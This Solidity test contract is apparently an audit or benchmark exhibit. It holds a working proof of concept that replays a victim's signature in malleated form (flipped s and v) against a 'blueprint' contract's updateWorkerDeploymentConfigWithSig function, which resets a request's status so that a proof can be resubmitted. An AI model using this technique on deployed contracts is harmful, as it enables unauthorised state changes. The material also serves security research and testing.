// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_112_L11_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_admin_action", 1);

        address alice = vm.addr(0xA11CE);
        address bob = address(0xB0B);
        address worker = address(0x4d6585D89F889F29f77fd7Dd71864269BA1B31df);

        _victim(alice);
        _attacker(bob);
        _protocol(address(blueprint));

        _setupPayment();

        bytes32 pid = projectId;
        string memory config = "config1";
        bytes32 reqId = _createAgent(alice, worker, pid, "proposal");
        _submitProof(worker, pid, reqId, "proof1");

        bytes memory mal = _malleate(_sign(pid, config));
        vm.prank(bob);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), pid, reqId, config, mal);

        // If the malleated signature was accepted, status was reset to Pickup,
        // so the worker can submit a proof again.
        vm.prank(worker);
        blueprint.submitProofOfDeployment(pid, reqId, "oldProof");
    }

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 0);
    }

    function _createAgent(address alice, address worker, bytes32 pid, string memory proposal)
        private
        returns (bytes32)
    {
        vm.prank(alice);
        return blueprint.createAgentWithToken(pid, proposal, worker, "server", address(mockToken));
    }

    function _submitProof(address worker, bytes32 pid, bytes32 reqId, string memory proof) private {
        vm.prank(worker);
        blueprint.submitProofOfDeployment(pid, reqId, proof);
    }

    function _sign(bytes32 pid, string memory config) private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, config, "app.crestal.network");
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        return abi.encodePacked(r, s, v);
    }

    function _malleate(bytes memory sig) private pure returns (bytes memory) {
        require(sig.length == 65, "sig length");
        bytes32 r;
        bytes32 s;
        uint8 v;
        assembly {
            r := mload(add(sig, 32))
            s := mload(add(sig, 64))
            v := byte(0, mload(add(sig, 96)))
        }
        uint256 n = 0xFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFEBAAEDCE6AF48A03BBFD25E8CD0364141;
        uint256 s2 = n - uint256(s);
        uint8 v2 = v == 27 ? 28 : 27;
        return abi.encodePacked(r, bytes32(s2), v2);
    }
}
